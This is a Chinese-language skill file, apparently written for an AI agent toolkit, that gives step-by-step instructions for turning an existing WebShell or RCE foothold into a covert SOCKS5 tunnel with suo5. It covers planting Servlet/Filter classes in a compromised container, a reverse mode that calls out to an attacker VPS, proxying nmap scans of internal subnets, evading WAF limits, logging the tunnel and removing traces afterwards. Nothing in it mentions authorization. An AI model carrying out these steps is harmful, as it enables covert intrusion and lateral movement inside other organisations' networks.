---
name: suo5-tunnel
category: 内网穿透与横向
requires: [node]
summary: 通过已有 WebShell / 任意 HTTP 写点把内网流量代理成 SOCKS5（suo5），内网突破首选；含前置条件与失败判据
---

# suo5-tunnel —— 走 WebShell 建 SOCKS5

## 什么时候用

已经拿到一台能写文件 / 能执行代码的机器（WebShell、RCE、上传点），目标只能出 HTTP(S)，
需要把内网端口"拉"出来给自己扫。**suo5 的核心是把请求伪装成正常 HTTP 流量**，
比 chisel 更低调，比 frp 更轻。

适用前提（缺一不可）：
1. 有一个**能执行 Java 或 能落地字节码**的入口（suo5 服务端是 jar → 也可转 .class 塞进 WebShell）
2. 目标出网不走严格白名单（纯 HTTP 通常能过）
3. 你有一条**稳定的正向访问**路径到那个入口

## 三种落地方式

**A. 塞 .class（最隐蔽，WebShell 上传即可）**

```bash
# 取即用 jar，解出里面要用的 class
curl -L -o suo5.jar https://github.com/zema1/suo5/releases/latest/download/suo5.jar
unzip -o suo5.jar -d suo5-x
# 关键类在 suo5-x/suo5/ 下，按目标容器版本选：
#   Suo5Servlet.class   → Tomcat/通用 Servlet 容器，web.xml 注册或打到 servlet 路径
#   Suo5Filter.class    → 只能上传 filter 时
```

上传后用 webshell 去 `loadClass` / 重新注册；也可以直接找能注册 Servlet 的路径。

**B. 直接 jar（目标有 Java 执行能力）**

```bash
java -jar suo5.jar --listen 0.0.0.0:8080 --target http://127.0.0.1:8080/tunnel
```

**C. 反向模式（入口只能服务端主动出网时）**

```bash
# 目标侧
java -jar suo5.jar --target ws://your-vps:8080/tunnel
# VPS 侧
java -jar suo5.jar --listen 0.0.0.0:8080
```

## 客户端接入

```bash
# VPS / 本机起客户端，把远端 1080 变成本地 SOCKS5
./suo5 -t http://target/tunnel -l 127.0.0.1:1080

# 验证（一定要验，很多"建好了"其实是假的）
curl --socks5-hostname 127.0.0.1:1080 http://10.0.0.5:8080/ -m 10 -v
proxychains4 -q nmap -sT -Pn -p 22,80,445,3389,6379 10.0.0.0/24
```

## 决定性排查表

| 现象 | 原因 | 动作 |
| --- | --- | --- |
| 客户端连上但 SOCKS 不通 | 服务端类没真正注册，请求打到了 404 | 先 `curl -v "http://target/tunnel?suo5"` 看有没有 suo5 的响应特征 |
| 一连就断 | 中间层（WAF/反代）限制单连接时长或 body 大小 | 降并发、开分块，`-b` 调小 buffer |
| 只能通 HTTP 不能通 TCP | 走的是 WebSocket 升级被拦 | 换 `--mode` 到纯 HTTP 轮询 |
| 目标 CPU 飙高 | 隧道被当成了正常业务流量在放大 | 立刻停，换低频轮询模式 |

## 落库（务必做）

```powershell
node E:\DSH\tai-kit\bin\tai.mjs tunnel add --kind suo5 --port 1080 `
  --endpoint "socks5://127.0.0.1:1080 -> http://target/tunnel" --note "经 WebShell 落地，入口 asset a_xxx"
```

隧道不落库，下次会话你就忘了这条链是怎么接的 —— 这正是台账要解决的问题。

## 用完的清理

- 删掉上传的 `.class` / `.jar`（`suo5` 的类文件在容器里重启后通常会消失，但别赌）
- 移除注册的 Servlet / Filter 配置
- VPS 侧 kill 客户端，确认 1080 不再监听
